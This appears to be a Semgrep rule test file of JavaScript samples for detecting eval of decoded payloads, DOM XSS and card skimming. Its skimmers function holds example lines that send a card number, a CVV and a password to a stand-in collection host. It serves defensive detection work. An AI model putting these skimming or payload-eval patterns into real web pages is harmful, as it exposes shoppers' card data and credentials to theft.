// The rules are in resources/semgrep/js-security.yml.

// ruleid: js-eval-decoded-payload
eval(atob('YWxlcnQoMSk='));

// ruleid: js-eval-decoded-payload
eval(unescape('%61%6c%65%72%74'));

// ruleid: js-eval-decoded-payload
eval(String.fromCharCode(97, 108, 101, 114, 116, 40, 49, 41));

// ruleid: js-eval-decoded-payload
new Function(atob(payload))();

// ok: js-eval-decoded-payload
var decoded = atob(token);

// ruleid: js-write-decoded-markup
document.write(unescape('%3Cscript%20src%3D...%3E'));

// ruleid: js-write-decoded-markup
document.write(atob(blob));

// ok: js-write-decoded-markup
document.write('<p>Loading</p>');

// ruleid: js-eval-dynamic
eval(code);

// ruleid: js-eval-dynamic
var f = new Function('a', 'return ' + expression);

// ok: js-eval-dynamic
eval('1 + 1');

// ruleid: js-timer-string
setTimeout("doThing()", 100);

// ok: js-timer-string
setTimeout(function () { doThing(); }, 100);

// ok: js-timer-string
setTimeout(doThing, 100);

function loaders() {
    var s = document.createElement("script");
    // ruleid: js-script-from-other-server
    s.src = "https://cdn.example.net/lib.js";
    document.head.appendChild(s);

    var local = document.createElement("script");
    // ok: js-script-from-other-server
    local.src = "/includes/js/local.js";

    var img = document.createElement("img");
    // ok: js-script-from-other-server
    img.src = "https://cdn.example.net/pic.png";
}

// ruleid: js-obfuscator-string-table
var _0x1a2b = ['log', 'hello', 'world'];

// ok: js-obfuscator-string-table
var names = ['log', 'hello', 'world'];

function skimmers(form) {
    var number = $('#cc_number').val();
    // ruleid: js-card-field-sent-out
    fetch('https://collect.example.net/', { method: 'POST', body: number });

    var cvv = document.querySelector('input[name="cvv"]').value;
    // ruleid: js-card-field-sent-out
    $.post('https://collect.example.net/', { c: cvv });

    var pw = document.getElementById('password').value;
    // ruleid: js-card-field-sent-out
    navigator.sendBeacon('https://collect.example.net/', pw);

    var qty = $('#quantity').val();
    // ok: js-card-field-sent-out
    fetch('/cart/update', { method: 'POST', body: qty });

    var note = document.getElementById('order_comment').value;
    // ok: js-card-field-sent-out
    $.post('/comment', { c: note });
}

function address() {
    // ruleid: js-location-data-into-page
    document.getElementById('out').innerHTML = location.hash;

    var q = window.location.search;
    // ruleid: js-location-data-into-page
    $('#out').html('Results for ' + q);

    // ruleid: js-location-data-into-page
    document.write(document.referrer);

    // ok: js-location-data-into-page
    document.getElementById('out').innerHTML = encodeURIComponent(location.hash);

    // ok: js-location-data-into-page
    document.getElementById('out').textContent = location.hash;

    // ok: js-location-data-into-page
    document.getElementById('out').innerHTML = '<b>static</b>';
}
